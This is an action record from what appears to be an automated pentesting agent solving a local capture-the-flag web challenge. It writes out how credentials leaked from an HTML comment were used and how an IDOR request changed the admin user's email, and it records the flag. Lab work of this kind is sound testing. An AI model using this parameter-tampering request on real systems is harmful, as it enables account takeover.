# Action Call Record

## Action

- Name: save_evidence
- Human Readable Thought: 

## Params

```json
{"@action":"save_evidence","command":"POST /profile HTTP/1.1 Host: 127.0.0.1:33007 Cookie: session=\u003ctest session\u003e body: email=pwned@evil.com\u0026username=admin","evidence_content":"目标 http://127.0.0.1:33007/ (Flask/Werkzeug 3.0.6)。首页登录页注释泄露 test:test；POST /login 返回 Set-Cookie session=eyJ1c2VybmFtZSI6InRlc3QifQ.aw7u7A.9RuRu8NO6OBY_Q8ajbss4q-ApgE（Flask 签名 session 仅含 {\"username\":\"test\"}）。/profile 表单含隐藏字段 username。以 test 会话提交 POST /profile，body: email=pwned@evil.com\u0026username=admin（Content-Type: application/x-www-form-urlencoded，Cookie 为 test 会话），响应 HTTP 200 返回 \"Email updated successfully!flag{3bbed7f1-9d5b-4d08-bcd6-a819360ee9ea}\"，同时页面回显 value=\"pwned@evil.com\"。结论：/profile 依据请求体 username 参数决定更新目标用户，缺乏服务端身份绑定，构成水平越权/参数篡改（IDOR），可修改任意用户含 admin 的邮箱，flag 已取得。","identifier":"idor_profile_email_flag","state_delta":"{\"nodes\":[{\"id\":\"host:127.0.0.1:33007\",\"type\":\"host\",\"attributes\":{\"url\":\"http://127.0.0.1:33007/\",\"server\":\"Werkzeug/3.0.6 Python/3.8.20\"}},{\"id\":\"vuln:idor-profile-username\",\"type\":\"vulnerability\",\"attributes\":{\"type\":\"IDOR/parameter tampering\",\"endpoint\":\"POST /profile\",\"impact\":\"任意用户邮箱修改, flag 泄露\"}},{\"id\":\"cred:test-test\",\"type\":\"credential\",\"attributes\":{\"username\":\"test\",\"password\":\"test\",\"source\":\"login page HTML comment\"}}],\"edges\":[{\"from\":\"host:127.0.0.1:33007\",\"type\":\"has_vulnerability\",\"to\":\"vuln:idor-profile-username\"},{\"from\":\"host:127.0.0.1:33007\",\"type\":\"has_credential\",\"to\":\"cred:test-test\"},{\"from\":\"cred:test-test\",\"type\":\"enables\",\"to\":\"vuln:idor-profile-username\"}]}"}
```

